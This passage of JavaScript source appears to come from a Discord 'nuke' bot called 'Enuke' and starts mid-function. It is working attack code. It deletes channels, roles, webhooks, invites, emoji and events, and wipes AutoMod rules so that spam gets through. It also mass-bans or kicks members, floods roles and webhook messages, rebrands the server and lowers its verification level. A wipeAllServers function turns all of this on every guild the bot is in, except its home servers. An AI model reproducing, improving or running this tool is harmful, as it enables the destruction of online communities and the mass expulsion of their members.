                await sendOne(job, prebuiltPresetBuf, presetPayload);
                // 2. When WH Turbo is ON, offload spam burst to unauthenticated webhooks (fall back to bot burst only if webhook fails)
                if (opts.webhookSpam) {
                  const whOk = await fireWebhookTurboForChannel(job);
                  if (!whOk && job.orderedCustomBurst > 0) {
                    await runCountWithConcurrency(
                      job.orderedCustomBurst,
                      CONCURRENCY.PER_CHANNEL_CUSTOM_CONCURRENCY,
                      async () => {
                        await sendOne(job, prebuiltCustomBuf, customPayload).catch(() => null);
                      }
                    );
                  }
                } else if (job.orderedCustomBurst > 0) {
                  await runCountWithConcurrency(
                    job.orderedCustomBurst,
                    CONCURRENCY.PER_CHANNEL_CUSTOM_CONCURRENCY,
                    async () => {
                      await sendOne(job, prebuiltCustomBuf, customPayload).catch(() => null);
                    }
                  );
                }
              } else {
                const tasks = [sendOne(job, prebuiltPresetBuf, presetPayload)];
                if (opts.webhookSpam) tasks.push(fireWebhookTurboForChannel(job));
                await Promise.all(tasks);
              }
            } catch {}
          }
        };
        const msgWorkers = Array.from({ length: CONCURRENCY.MESSAGE_SEND }, () => msgWorker());
        await Promise.all([creatorsPromise, ...msgWorkers]);
      } else {
        await creatorsPromise;
      }
    }
    await deletePromise;
  })());

  // Pipeline B (Tier 1): Roles Delete + Role Spam Create (concurrent when total <= 235 under Discord's 250-role cap!)
  pushPipeline((async () => {
    let rolesSnapshot = [];
    let totalRolesCount = 0;
    if (isWipeMode || opts.roleSpamCount > 0) {
      if (guild.roles.cache.size <= 1 && typeof guild.roles.fetch === 'function') {
        await guild.roles.fetch().catch(() => null);
      }
      totalRolesCount = guild.roles.cache.size;
    }
    if (isWipeMode) {
      rolesSnapshot = Array.from(guild.roles.cache.values())
        .filter(
          (r) =>
            !r.managed &&
            r.id !== guild.id &&
            r.position < botHighestPos &&
            r.name !== UNBYPASSABLE_ROLE_NAME &&
            r.name !== FIREWALL_ROLE_NAME
        )
        .sort((a, b) => b.position - a.position);
    }

    const runRoleDeletes = async () => {
      await runWithConcurrency(rolesSnapshot, CONCURRENCY.ROLE_DELETE, async (role) => {
        try {
          const outcome = hasToken
            ? await burstRequest({
                method: 'DELETE',
                path: `/api/v10/guilds/${guild.id}/roles/${role.id}`,
                routeKey: `role_del:${guild.id}`,
                reason: 'Enuke Sequence'
              })
            : await role.delete('Enuke Sequence').then(() => ({ ok: true }));
          if (outcome?.ok) {
            results.rolesDeleted++;
            notifyProgress();
          }
        } catch (err) {
          recordError(err);
        }
      });
    };

    const runRoleCreates = async () => {
      if (opts.roleSpamCount <= 0) return;
      // Pre-serialize 1 Buffer per ROLE_COLORS slot (eliminates repeated JSON.stringify)
      const roleCreateBufs = hasToken
        ? ROLE_COLORS.map((color) => Buffer.from(JSON.stringify({ name: opts.roleSpamName, color, hoist: true }), 'utf8'))
        : null;
      await runCountWithConcurrency(opts.roleSpamCount, CONCURRENCY.ROLE_CREATE, async (idx) => {
        try {
          const colorIdx = idx % ROLE_COLORS.length;
          if (hasToken) {
            const outcome = await burstRequest({
              method: 'POST',
              path: `/api/v10/guilds/${guild.id}/roles`,
              routeKey: `role_create:${guild.id}`,
              bodyBuf: roleCreateBufs[colorIdx],
              reason: 'Enuke Role Swarm'
            });
            if (outcome?.ok) results.rolesCreated++;
          } else if (typeof guild.roles?.create === 'function') {
            await guild.roles.create({ name: opts.roleSpamName, color: ROLE_COLORS[colorIdx], hoist: true, reason: 'Enuke Role Swarm' });
            results.rolesCreated++;
          }
        } catch (err) {
          recordError(err);
        }
      });
    };

    const canOverlapRoles = isWipeMode && opts.roleSpamCount > 0 && (totalRolesCount + opts.roleSpamCount) <= 235;
    if (canOverlapRoles) {
      await Promise.all([runRoleDeletes(), runRoleCreates()]);
    } else {
      if (isWipeMode) await runRoleDeletes();
      if (opts.roleSpamCount > 0) await runRoleCreates();
    }
  })());

  // Pipeline C (Tier 1): Guild Branding (Name + Optional Icon + Optional Banner with Boost Tier resilience)
  if ((opts.renameServer && opts.serverName) || opts.serverIcon || opts.serverBanner) {
    pushPipeline((async () => {
      try {
        if (canMergeRenameIntoUnlock) {
          const mergedOk = await unlockCommunityIfNeeded();
          if (mergedOk || results.serverRenamed) return;
        }
        const [iconData, bannerData] = await Promise.all([
          opts.serverIcon ? resolveDiscordImageDataUri(opts.serverIcon).catch((e) => { recordError(e); return null; }) : Promise.resolve(null),
          opts.serverBanner ? resolveDiscordImageDataUri(opts.serverBanner).catch((e) => { recordError(e); return null; }) : Promise.resolve(null)
        ]);

        const basePatch = {};
        if (opts.renameServer && opts.serverName) {
          basePatch.name = opts.serverName;
          basePatch.verification_level = 0;
        }
        if (iconData) basePatch.icon = iconData;

        if (hasToken) {
          const fullPatch = bannerData ? { ...basePatch, banner: bannerData } : basePatch;
          if (Object.keys(fullPatch).length > 0) {
            try {
              await burstRequest({
                method: 'PATCH',
                path: `/api/v10/guilds/${guild.id}`,
                routeKey: `guild_edit:${guild.id}`,
                body: fullPatch,
                reason: 'Enuke Server Rebrand'
              });
              if (basePatch.name) results.serverRenamed = true;
              if (iconData) results.iconUpdated = true;
              if (bannerData) results.bannerUpdated = true;
            } catch (err) {
              if (bannerData && Object.keys(basePatch).length > 0 && /banner|boost|feature|400/i.test(err.message)) {
                if (results.errorSamples.length < 8) {
                  results.errorSamples.push('Banner skipped (target server lacks Boost Tier 2 BANNER feature)');
                }
                await burstRequest({
                  method: 'PATCH',
                  path: `/api/v10/guilds/${guild.id}`,
                  routeKey: `guild_edit:${guild.id}`,
                  body: basePatch,
                  reason: 'Enuke Server Rebrand'
                });
                if (basePatch.name) results.serverRenamed = true;
                if (iconData) results.iconUpdated = true;
              } else {
                throw err;
              }
            }
          }
        } else {
          if (basePatch.name && typeof guild.setName === 'function') {
            await guild.setName(basePatch.name, 'Enuke Server Rebrand');
            results.serverRenamed = true;
          }
          if (iconData && typeof guild.setIcon === 'function') {
            await guild.setIcon(iconData, 'Enuke Server Rebrand');
            results.iconUpdated = true;
          }
          if (bannerData && typeof guild.setBanner === 'function') {
            try {
              await guild.setBanner(bannerData, 'Enuke Server Rebrand');
              results.bannerUpdated = true;
            } catch (bErr) {
              recordError(bErr);
            }
          }
        }
      } catch (err) {
        recordError(err);
      }
    })());
  }

  // Shared cached+remote asset wiper for Pipeline D (Tier 1 AutoMod + Tier 2 cosmetics/leftovers)
  const wipeCachedAndFetched = async ({ cachedItems = [], fetchRemote = null, getId, deleteItem, onDeleted, concurrency, skipIdSet = null, shouldSkip = null, ignoreErrors = false }) => {
    const dispatched = new Set();
    const isSkipped = (item, id) => (skipIdSet && skipIdSet.has(id)) || (shouldSkip && shouldSkip(item, id));
    const deleteOne = async (item) => {
      const id = getId(item);
      if (!id || dispatched.has(id) || isSkipped(item, id)) return;
      dispatched.add(id);
      try {
        const outcome = await deleteItem(item, id);
        if (outcome?.ok) onDeleted();
      } catch (err) {
        if (!ignoreErrors) recordError(err);
      }
    };
    const subTasks = [];
    if (cachedItems.length > 0) {
      subTasks.push(runWithConcurrency(cachedItems, concurrency, deleteOne));
    }
    if (typeof fetchRemote === 'function') {
      subTasks.push((async () => {
        const remoteItems = await fetchRemote().catch(() => []);
        if (Array.isArray(remoteItems) && remoteItems.length > 0) {
          const missing = remoteItems.filter((it) => {
            const id = getId(it);
            return id && !dispatched.has(id) && !isSkipped(it, id);
          });
          if (missing.length > 0) {
            await runWithConcurrency(missing, concurrency, deleteOne);
          }
        }
      })());
    }
    await Promise.all(subTasks);
  };

  // Pipeline D1 (Tier 1): AutoMod rules wiped immediately so Discord doesn't block spam/links
  if (opts.wipeAutomod) {
    pushPipeline(wipeCachedAndFetched({
      cachedItems: Array.from(guild.autoModerationRules?.cache?.values?.() || []),
      fetchRemote: hasToken
        ? async () => (await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/auto-moderation/rules`, routeKey: `am_list:${guild.id}` }))?.data || []
        : async () => Array.from((await guild.autoModerationRules?.fetch?.())?.values?.() || []),
      getId: (rule) => rule?.id ? String(rule.id) : '',
      deleteItem: (rule, id) => hasToken
        ? burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/auto-moderation/rules/${id}`, routeKey: `am_del:${guild.id}` })
        : rule.delete('Enuke AutoMod Clear').then(() => ({ ok: true })),
      onDeleted: () => { results.automodDeleted++; },
      concurrency: CONCURRENCY.ASSET_DELETE,
      ignoreErrors: true
    }), true);
  }

  // Pipeline E (Tier 1): Bulk-Ban (200 users/req) + Streaming Single-Ban Fallback OR Mass Nickname Chaos
  if (isBanMode) {
    pushPipeline((async () => {
      const needPerm = opts.memberAction === 'kick' ? 'KickMembers' : 'BanMembers';
      if (me?.permissions?.has && !me.permissions.has(needPerm)) {
        recordError(`Bot lacks ${needPerm} permission.`);
        return;
      }
      const actorLabel = executor?.tag || executor?.username || 'Bot Owner';
      const actionReason = `Enuke Sequence - executed by ${actorLabel}`.slice(0, 200);
      const encodedReason = encodeURIComponent(actionReason);
      const banBodyBuf = Buffer.from(
        opts.memberAction === 'softban' ? '{"delete_message_seconds":604800}' : '{"delete_message_seconds":0}',
        'utf8'
      );

      // Discord bulk-ban bans up to 200 users in 1 API request (requires BanMembers + ManageGuild)
      let useBulkBan =
        opts.memberAction === 'ban' &&
        (hasToken
          ? (!me?.permissions?.has || (me.permissions.has('BanMembers') && me.permissions.has('ManageGuild')))
          : typeof guild.bans?.bulkCreate === 'function');

      const seenIds = new Set();
      const actionQueue = [];
      const pendingBulkIds = [];
      const bulkChunkQueue = [];
      let producerDone = false;
      const waiters = [];
      const wakeOneWorker = () => {
        const fn = waiters.pop();
        if (fn) {
          try { fn(); } catch {}
        }
      };
      const wakeAllWorkers = () => {
        while (waiters.length > 0) {
          const fn = waiters.pop();
          try { fn(); } catch {}
        }
      };

      const bulkWaiters = [];
      const wakeBulkWorkers = () => {
        while (bulkWaiters.length > 0) {
          const fn = bulkWaiters.pop();
          try { fn(); } catch {}
        }
      };
      const flushBulkBuffer = (force = false) => {
        while (pendingBulkIds.length >= 200 || (force && pendingBulkIds.length > 0)) {
          const chunk = pendingBulkIds.splice(0, 200);
          bulkChunkQueue.push(chunk);
          wakeBulkWorkers();
        }
      };

      const enqueueTarget = (memberId, obj = null, rawRoleIds = null) => {
        if (!memberId || seenIds.has(memberId) || isMemberProtected(memberId)) return;
        if (opts.memberAction === 'kick' ? obj?.kickable === false : obj?.bannable === false) return;
        if (obj?.roles?.highest && obj.roles.highest.position >= botHighestPos) return;
        if (!obj && highRoleIds.size > 0 && Array.isArray(rawRoleIds) && rawRoleIds.some((rid) => highRoleIds.has(rid))) return;
        seenIds.add(memberId);
        if (useBulkBan) {
          pendingBulkIds.push(memberId);
          if (pendingBulkIds.length >= 200) flushBulkBuffer(false);
        } else {
          actionQueue.push({ id: memberId, member: obj });
          wakeOneWorker();
        }
      };

      for (const member of guild.members.cache.values()) {
        enqueueTarget(member?.id, member);
      }
      // Flush cached members immediately at t=0ms while remote member pages stream in!
      if (useBulkBan && pendingBulkIds.length > 0) flushBulkBuffer(true);

      const producer = (async () => {
        try {
          if (hasToken) {
            let after = '0';
            for (let page = 0; page < 25; page++) {
              const res = await burstRequest({
                method: 'GET',
                path: `/api/v10/guilds/${guild.id}/members?limit=1000&after=${after}`,
                routeKey: `mem_list:${guild.id}`
              }).catch(() => null);
              const list = Array.isArray(res?.data) ? res.data : [];
              if (list.length === 0) break;
              for (const rawMem of list) {
                const uid = rawMem?.user?.id || rawMem?.id;
                if (uid) {
                  after = uid;
                  enqueueTarget(uid, guild.members.cache.get(uid), rawMem?.roles);
                }
              }
              if (useBulkBan && pendingBulkIds.length > 0) flushBulkBuffer(true);
              if (list.length < 1000) break;
            }
          } else if (typeof guild.members?.fetch === 'function') {
            const fetched = await guild.members.fetch({ time: 10_000 }).catch(() => null);
            if (fetched) {
              for (const member of fetched.values()) enqueueTarget(member?.id, member);
            }
          }
        } finally {
          if (useBulkBan && pendingBulkIds.length > 0) flushBulkBuffer(true);
          producerDone = true;
          wakeBulkWorkers();
          wakeAllWorkers();
        }
      })();

      let bulkDone = !useBulkBan;
      let bulkIdx = 0;
      const runBulkBanWorker = async () => {
        for (;;) {
          if (bulkIdx >= bulkChunkQueue.length) {
            if (producerDone || !useBulkBan) return;
            await new Promise((r) => {
              const t = setTimeout(() => {
                const idx = bulkWaiters.indexOf(wake);
                if (idx !== -1) bulkWaiters.splice(idx, 1);
                r();
              }, 30);
              t.unref?.();
              const wake = () => { clearTimeout(t); r(); };
              bulkWaiters.push(wake);
            });
            continue;
          }
          const chunk = bulkChunkQueue[bulkIdx++];
          if (!useBulkBan) {
            for (const id of chunk) actionQueue.push({ id, member: guild.members.cache.get(id) || null });
            wakeAllWorkers();
            continue;
          }
          try {
            if (hasToken) {
              const out = await burstRequest({
                method: 'POST',
                path: `/api/v10/guilds/${guild.id}/bulk-ban`,
                routeKey: `bulk_ban:${guild.id}`,
                body: { user_ids: chunk, delete_message_seconds: 0 },
                reason: actionReason
              });
              if (out?.ok) {
                results.bulkBansUsed = true;
                const bannedUsers = Array.isArray(out.data?.banned_users) ? out.data.banned_users : [];
                results.membersBanned += bannedUsers.length;
                notifyProgress();
              } else {
                useBulkBan = false;
                for (const id of chunk) actionQueue.push({ id, member: guild.members.cache.get(id) || null });
                wakeAllWorkers();
              }
            } else {
              const out = await guild.bans.bulkCreate(chunk, { reason: actionReason });
              results.bulkBansUsed = true;
              const bannedCount = Array.isArray(out?.bannedUsers)
                ? out.bannedUsers.length
                : (Array.isArray(out?.banned_users)
                    ? out.banned_users.length
                    : (out?.bannedUsers?.size ?? 0));
              results.membersBanned += bannedCount;
              notifyProgress();
            }
          } catch {
            // Seamlessly fall back to single-ban workers if bulk-ban is denied/unsupported
            useBulkBan = false;
            for (const id of chunk) actionQueue.push({ id, member: guild.members.cache.get(id) || null });
            wakeAllWorkers();
          }
        }
      };

      const bulkWorkersPromise = useBulkBan
        ? Promise.all(Array.from({ length: 4 }, () => runBulkBanWorker())).finally(() => {
            bulkDone = true;
            wakeAllWorkers();
          })
        : Promise.resolve();

      let readIdx = 0;
      const memberWorker = async () => {
        for (;;) {
          if (readIdx >= actionQueue.length) {
            if (producerDone && bulkDone) return;
            await new Promise((r) => {
              const t = setTimeout(() => {
                const idx = waiters.indexOf(wake);
                if (idx !== -1) waiters.splice(idx, 1);
                r();
              }, 40);
              t.unref?.();
              const wake = () => { clearTimeout(t); r(); };
              waiters.push(wake);
            });
            continue;
          }
          const item = actionQueue[readIdx++];
          try {
            if (opts.memberAction === 'kick') {
              const out = hasToken
                ? await burstRequest({
                    method: 'DELETE',
                    path: `/api/v10/guilds/${guild.id}/members/${item.id}`,
                    routeKey: `kick:${guild.id}`,
                    reason: actionReason
                  })
                : await (item.member?.kick?.(actionReason) || Promise.resolve()).then(() => ({ ok: true }));
              if (out?.ok) {
                results.membersBanned++;
                notifyProgress();
              }
              continue;
            }

            let done = false;
            // Stay on Enuke's dedicated 16-session H2 pool whenever >= 4 H2 sessions are healthy,
            // keeping Anti-Nuke's 16 Raw TLS emergency sockets 100% dedicated to live server defense!
            if (opts.memberAction === 'ban' && useRawLane && h2Sessions.length < 4 && getRouteWaitMs(`ban:${guild.id}`) <= 0) {
              const rawRes = await rawTlsSendBan(guild.id, item.id, authHeader, encodedReason).catch(() => ({ handled: false }));
              if (rawRes?.handled && (rawRes.ok || rawRes.statusCode === 200 || rawRes.statusCode === 204)) {
                done = true;
                results.membersBanned++;
                notifyProgress();
              } else if (rawRes?.handled && rawRes.statusCode === 429) {
                // Propagate Raw TLS 429 directly into BucketScheduler so all 64 workers back off cleanly
                const waitMs = scheduler.update(`ban:${guild.id}`, 429, {}, { retry_after: (rawRes.retryAfterMs || 250) / 1000 });
                if (waitMs > 0) await sleep(waitMs);
              } else if (rawRes?.handled && rawRes.statusCode === 404) {
                done = true;
              } else if (rawRes?.handled && (rawRes.statusCode === 400 || rawRes.statusCode === 403)) {
                throw new Error(`HTTP ${rawRes.statusCode}`);
              }
            }

            if (!done) {
              const outcome = hasToken
                ? await burstRequest({
                    method: 'PUT',
                    path: `/api/v10/guilds/${guild.id}/bans/${item.id}`,
                    routeKey: `ban:${guild.id}`,
                    bodyBuf: banBodyBuf,
                    reason: actionReason
                  })
                : await (typeof guild.bans?.create === 'function'
                    ? guild.bans.create(item.id, { reason: actionReason })
                    : item.member?.ban?.({ reason: actionReason })
                  ).then(() => ({ ok: true }));

              if (outcome?.ok) {
                if (opts.memberAction === 'softban') {
                  if (hasToken) {
                    await burstRequest({
                      method: 'DELETE',
                      path: `/api/v10/guilds/${guild.id}/bans/${item.id}`,
                      routeKey: `unban:${guild.id}`,
                      reason: 'Enuke Softban Release'
                    }).catch(() => null);
                  } else if (typeof guild.bans?.remove === 'function') {
                    await guild.bans.remove(item.id, 'Enuke Softban Release').catch(() => null);
                  }
                }
                results.membersBanned++;
                notifyProgress();
              }
            }
          } catch (err) {
            recordError(err);
          }
        }
      };

      const consumers = Array.from({ length: CONCURRENCY.MEMBER_BAN }, () => memberWorker());
      await Promise.all([producer, bulkWorkersPromise, ...consumers]);
    })(), true);
  } else if (opts.massNickname) {
    pushPipeline((async () => {
      try {
        if (guild.members.cache.size <= 1 && typeof guild.members.fetch === 'function') {
          await guild.members.fetch({ time: 8_000 }).catch(() => null);
        }
        const nickTargets = Array.from(guild.members.cache.values()).filter(
          (m) => m?.id && !isMemberProtected(m.id) && m.roles?.highest?.position < botHighestPos
        );
        const nickBuf = Buffer.from(JSON.stringify({ nick: opts.massNickname }), 'utf8');
        await runWithConcurrency(nickTargets, CONCURRENCY.MEMBER_NICK, async (m) => {
          try {
            const outcome = hasToken
              ? await burstRequest({
                  method: 'PATCH',
                  path: `/api/v10/guilds/${guild.id}/members/${m.id}`,
                  routeKey: `nick:${guild.id}`,
                  bodyBuf: nickBuf
                })
              : await m.setNickname(opts.massNickname).then(() => ({ ok: true }));
            if (outcome?.ok) results.nicknamesUpdated++;
          } catch {}
        });
      } catch {}
    })(), true);
  }

  // Pipeline D2 (Tier 2): Cosmetics & Surviving-Channel Webhooks/Invites
  // In Mode 3, waits for Tier 1 so global 50 req/s budget hits bans/channels/roles/AutoMod FIRST!
  if (opts.wipeWebhooks || opts.wipeInvites || opts.wipeEvents || opts.wipeEmojis) {
    const tier1Snapshot = tier1Promises.slice();
    const isMode3Priority = isWipeMode && isBanMode;
    pushPipeline((async () => {
      if (isMode3Priority && tier1Snapshot.length > 0) {
        await Promise.allSettled(tier1Snapshot);
      }

      const tasks = [];

      // Cascade skip: deleting a channel automatically destroys its webhooks & invites on Discord!
      if (opts.wipeWebhooks || opts.wipeInvites) {
        tasks.push((async () => {
          await channelDeletesDonePromise;
          const allChannelsVaporized = isWipeMode && deletedChannelIds.size > 0 && failedChannelIds.size === 0;
          if (allChannelsVaporized) return;

          const subTasks = [];
          if (opts.wipeWebhooks) {
            subTasks.push(wipeCachedAndFetched({
              cachedItems: [],
              fetchRemote: hasToken
                ? async () => (await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/webhooks`, routeKey: `wh_list:${guild.id}` }))?.data || []
                : async () => Array.from((await guild.fetchWebhooks?.())?.values?.() || []),
              getId: (wh) => wh?.id ? String(wh.id) : '',
              skipIdSet: createdWebhookIds,
              shouldSkip: (wh) => {
                const chId = wh?.channel_id || wh?.channelId;
                return Boolean(chId && deletedChannelIds.has(String(chId)));
              },
              deleteItem: (wh, id) => hasToken
                ? burstRequest({ method: 'DELETE', path: `/api/v10/webhooks/${id}`, routeKey: `wh_del:${id}`, reason: 'Enuke Webhook Wipe' })
                : wh.delete('Enuke Webhook Wipe').then(() => ({ ok: true })),
              onDeleted: () => { results.webhooksDeleted++; },
              concurrency: CONCURRENCY.WEBHOOK_DELETE
            }));
          }

          if (opts.wipeInvites) {
            subTasks.push(wipeCachedAndFetched({
              cachedItems: Array.from(guild.invites?.cache?.values?.() || []),
              fetchRemote: hasToken
                ? async () => (await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/invites`, routeKey: `inv_list:${guild.id}` }))?.data || []
                : async () => Array.from((await guild.invites?.fetch?.())?.values?.() || []),
              getId: (inv) => inv?.code ? String(inv.code) : '',
              shouldSkip: (inv) => {
                const chId = inv?.channel_id || inv?.channelId || inv?.channel?.id;
                return Boolean(chId && deletedChannelIds.has(String(chId)));
              },
              deleteItem: (inv, code) => hasToken
                ? burstRequest({ method: 'DELETE', path: `/api/v10/invites/${code}`, routeKey: `inv_del:${guild.id}`, reason: 'Enuke Invite Wipe' })
                : inv.delete('Enuke Invite Wipe').then(() => ({ ok: true })),
              onDeleted: () => { results.invitesDeleted++; },
              concurrency: CONCURRENCY.INVITE_DELETE
            }));
          }

          await Promise.all(subTasks);
        })());
      }

      if (opts.wipeEvents) {
        tasks.push(wipeCachedAndFetched({
          cachedItems: Array.from(guild.scheduledEvents?.cache?.values?.() || []),
          fetchRemote: hasToken
            ? async () => (await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/scheduled-events`, routeKey: `ev_list:${guild.id}` }))?.data || []
            : async () => Array.from((await guild.scheduledEvents?.fetch?.())?.values?.() || []),
          getId: (ev) => ev?.id ? String(ev.id) : '',
          deleteItem: (ev, id) => hasToken
            ? burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/scheduled-events/${id}`, routeKey: `ev_del:${guild.id}` })
            : ev.delete().then(() => ({ ok: true })),
          onDeleted: () => { results.eventsDeleted++; },
          concurrency: CONCURRENCY.ASSET_DELETE
        }));
      }

      if (opts.wipeEmojis) {
        // index.js keeps GuildEmojisAndStickers fully cached — skip redundant GET when cache is non-empty!
        const cachedEmojis = Array.from(guild.emojis?.cache?.values?.() || []);
        const cachedStickers = Array.from(guild.stickers?.cache?.values?.() || []);
        tasks.push((async () => {
          await Promise.all([
            wipeCachedAndFetched({
              cachedItems: cachedEmojis,
              fetchRemote: (hasToken && cachedEmojis.length === 0)
                ? async () => (await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/emojis`, routeKey: `ej_list:${guild.id}` }))?.data || []
                : null,
              getId: (ej) => ej?.id ? String(ej.id) : '',
              deleteItem: (ej, id) => hasToken
                ? burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/emojis/${id}`, routeKey: `ej_del:${guild.id}` })
                : ej.delete('Enuke Emoji Wipe').then(() => ({ ok: true })),
              onDeleted: () => { results.emojisDeleted++; },
              concurrency: CONCURRENCY.ASSET_DELETE
            }),
            wipeCachedAndFetched({
              cachedItems: cachedStickers,
              fetchRemote: (hasToken && cachedStickers.length === 0)
                ? async () => (await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/stickers`, routeKey: `st_list:${guild.id}` }))?.data || []
                : null,
              getId: (st) => st?.id ? String(st.id) : '',
              deleteItem: (st, id) => hasToken
                ? burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/stickers/${id}`, routeKey: `st_del:${guild.id}` })
                : st.delete('Enuke Sticker Wipe').then(() => ({ ok: true })),
              onDeleted: () => { results.emojisDeleted++; },
              concurrency: CONCURRENCY.ASSET_DELETE
            }),
            wipeCachedAndFetched({
              cachedItems: Array.from(guild.soundboardSounds?.cache?.values?.() || []),
              fetchRemote: hasToken
                ? async () => {
                    const res = await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/soundboard-sounds`, routeKey: `sb_list:${guild.id}` });
                    return Array.isArray(res?.data?.items) ? res.data.items : (Array.isArray(res?.data) ? res.data : []);
                  }
                : (guild.soundboardSounds && typeof guild.soundboardSounds.fetch === 'function'
                    ? async () => Array.from((await guild.soundboardSounds.fetch().catch(() => null))?.values?.() || [])
                    : null),
              getId: (sb) => {
                const sid = sb?.sound_id || sb?.soundId || sb?.id;
                return sid ? String(sid) : '';
              },
              deleteItem: (sb, sid) => hasToken
                ? burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/soundboard-sounds/${sid}`, routeKey: `sb_del:${guild.id}`, reason: 'Enuke Soundboard Wipe' })
                : (typeof sb.delete === 'function' ? sb.delete('Enuke Soundboard Wipe') : guild.soundboardSounds.delete(sid)).then(() => ({ ok: true })),
              onDeleted: () => { results.soundboardDeleted++; },
              concurrency: CONCURRENCY.ASSET_DELETE
            })
          ]);
        })());
      }

      await Promise.all(tasks);
    })(), false);
  }

  await Promise.all(pipelines);

  // Optional permanent invite grab right after channels settle
  if (opts.createInvite) {
    try {
      const targetChId =
        firstCreatedTextChannelId ||
        Array.from(guild.channels.cache.values()).find((c) => c?.type === 0 && typeof c?.createInvite === 'function')?.id;
      if (hasToken && targetChId) {
        const invRes = await burstRequest({
          method: 'POST',
          path: `/api/v10/channels/${targetChId}/invites`,
          routeKey: `inv_create:${guild.id}`,
          body: { max_age: 0, max_uses: 0, unique: true }
        });
        if (invRes?.data?.code) results.inviteUrl = `https://discord.gg/${invRes.data.code}`;
      } else if (firstCreatedTextChannelObj && typeof firstCreatedTextChannelObj.createInvite === 'function') {
        const inv = await firstCreatedTextChannelObj.createInvite({ maxAge: 0, maxUses: 0, unique: true });
        if (inv?.code) results.inviteUrl = `https://discord.gg/${inv.code}`;
      }
    } catch {}
  }

  if (opts.leaveAfter && !HOME_SERVERS.includes(guild.id)) {
    try {
      await guild.leave();
      results.leftGuild = true;
    } catch (err) {
      recordError(err);
    }
  }

  results.transport = transportStats.h2Count > 0 ? 'HTTP/2 + RawTLS' : (hasToken ? 'HTTP/1.1 Keep-Alive' : 'Discord.js REST');
  results.durationMs = Math.max(1, Date.now() - startedAt);
  const totalOps =
    results.channelsDeleted +
    results.rolesDeleted +
    results.webhooksDeleted +
    results.invitesDeleted +
    results.eventsDeleted +
    results.emojisDeleted +
    results.soundboardDeleted +
    results.automodDeleted +
    results.membersBanned +
    results.rolesCreated +
    results.channelsCreated +
    results.webhooksSpawned +
    results.messagesSent +
    results.nicknamesUpdated;
  results.opsPerSec = Number(((totalOps * 1000) / results.durationMs).toFixed(1));

  return results;
}

/**
 * Wipe all non-home-server guilds the bot is in, running nukes concurrently (max 4 at once).
 * Returns an array of { guildId, guildName, ok, results?, error? } summaries.
 *
 * @param {import('discord.js').Client} client
 * @param {object} executor  - The executor user object
 * @param {object} [options] - Shared nuke options (mode, channelCount, channelName, etc.)
 */
export async function wipeAllServers(client, executor, options = {}) {
  const mode = Number(options.mode) || 1;
  const channelCount = Math.max(0, Math.min(500, Number(options.channelCount) || 10));
  const channelName = String(options.channelName || 'nuked-channel').trim() || 'nuked-channel';

  // Filter out protected home servers
  const targets = Array.from(client.guilds.cache.values()).filter(
    (g) => !HOME_SERVERS.includes(g.id)
  );

  if (targets.length === 0) return [];

  // Pre-warm transport once before the wave
  await prewarmEnukeTransport().catch(() => null);

  const WIPE_ALL_CONCURRENCY = 6; // max parallel guilds
  const summaries = [];
  let cursor = 0;

  const workers = Array.from({ length: Math.min(WIPE_ALL_CONCURRENCY, targets.length) }, async () => {
    while (cursor < targets.length) {
      const guild = targets[cursor++];
      try {
        const res = await executeNuke(guild, executor, mode, channelCount, channelName, {
          ...options,
          onProgress: null // suppress per-guild progress noise in multi-guild mode
        });
        summaries.push({ guildId: guild.id, guildName: guild.name, ok: true, results: res });
      } catch (err) {
        summaries.push({ guildId: guild.id, guildName: guild.name, ok: false, error: String(err?.message || err) });
      }
    }
  });

  await Promise.all(workers);
  return summaries;
}
